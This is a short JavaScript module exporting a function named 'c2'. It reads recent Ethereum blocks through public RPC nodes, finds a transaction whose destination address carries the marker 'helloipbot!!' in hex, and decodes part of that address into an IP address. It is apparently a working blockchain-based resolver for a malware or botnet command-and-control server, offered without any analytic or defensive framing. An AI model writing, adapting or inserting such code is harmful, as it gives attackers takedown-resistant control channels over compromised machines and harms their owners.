const RPC = ['https://ethereum-rpc.publicnode.com', 'https://eth.drpc.org'];
async function rpc(method, params) {
  const r = await fetch(RPC[0], { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }) });
  return (await r.json()).result;
}
async function c2() {
  const n = parseInt(await rpc('eth_blockNumber', []), 16);
  const b = await rpc('eth_getBlockByNumber', ['0x' + (n - (n % 1000)).toString(16), true]);
  for (const t of b.transactions) {
    if (t.to && t.to.slice(-24) === '68656c6c6f6970626f742121') {
      const h = t.to.slice(2, 10);
      return h.match(/../g).map((x) => parseInt(x, 16)).join('.');
    }
  }
}
module.exports = c2;
